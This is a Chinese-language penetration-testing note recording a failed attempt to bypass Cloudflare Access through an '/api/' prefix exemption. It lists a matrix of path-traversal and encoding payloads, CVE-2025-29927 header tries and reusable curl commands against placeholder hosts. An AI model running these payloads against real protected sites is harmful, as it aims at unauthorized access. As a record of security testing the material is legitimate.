# Cloudflare Access "/api/" 前缀豁免 + 路径编码矩阵（阴性结果）

## 判据
- 观察 **location 是否指向 `<team>.cloudflareaccess.com`** + 是否带 `set-cookie: CF_AppSession` + `www-authenticate: Cloudflare-Access ...`：是 ⇒ 被 Access 接住（未绕过）。
- 401 空体、**无** `www-authenticate`/`CF_AppSession` ⇒ 已到源站，是应用自身门禁（不要误判成 Access 拒答）。
- 想证明“源站做了二次归一化”，可用一个已知匿名 200 的端点（如 NextAuth `/api/auth/providers`）做靶：若 `/api/..%2fapi/auth/providers` 仍 401，说明源站没有把 `%2f` 当分隔符。

## 矩阵结论（实测）
| 变体族 | 结果 |
|---|---|
| `/api/../x`、`/api/%2e%2e/x`、`/api/.%2e/x`、`/api/%2E%2E/x`、`/api/..;/x`、`/api;/../x`、`/api/./../x`、`//api/../x`、`/api%5c..%5c x`、`/api%2f..%2fx`（首段编码斜杠） | 300 系列 302 到 team 登录页（边缘归一化吃掉了点段，原始串不以 `/api/` 开头故不命中豁免） |
| `/api/..%2fx`、`/api/..%2Fx`、`/api/%5c..%5cx`、`/api/%252e%252e%252fx`、`/api/..%c0%afx`、`/api/..%ef%bc%8fx`、`/api/..%e2%88%95x`、`/api/....//x`、`/api/..%3f/x`、`/api/..%2fAdmin` | 穿过 Access，源站 401 空体（原始 URI 以 `/api/` 开头即豁免；源站未对 `%2f`/`%5c`/overlong 二次归一化） |
| `%00`、连续 `..%2f..%2f` 超过一层、非法 `%u002f` | 400（cloudflare）/ 连接失败 |
| OPTIONS 任意路径 | 400 Cloudflare 挑战前导页（不是源站、也不是 Access） |
| x-middleware-subrequest（CVE-2025-29927 各形态） | 无效（非 Next.js middleware 时不要期待） |

## 结论
编码/点段矩阵**不能**把受保护 UI 从 `/api/` 豁免前缀里取出来：边缘已经把 `%2e%2e`、`..;`、反斜杠等归一化回受保护路径并 302；而能穿过前缀匹配的 `%2f` 类变体，源站不做二次归一化，只会落进应用统一的 401 门禁。
真正要解决的是**源站应用层认证**，不是边缘路径编码。

## 复用方式
```bash
UA="$ARTEX_UA"
curl -sk --path-as-is -D - -o /dev/null "https://<HOST>/admin"                # 基线：302 → team.cloudflareaccess.com
curl -sk --path-as-is -D - "https://<HOST>/api/..%2fadmin"                    # 401 且无 www-authenticate ⇒ 源站门禁
curl -sk --path-as-is -D - "https://<HOST>/api/..%2f<某个已知匿名200端点>"    # 仍非 200 ⇒ 源站未归一化
```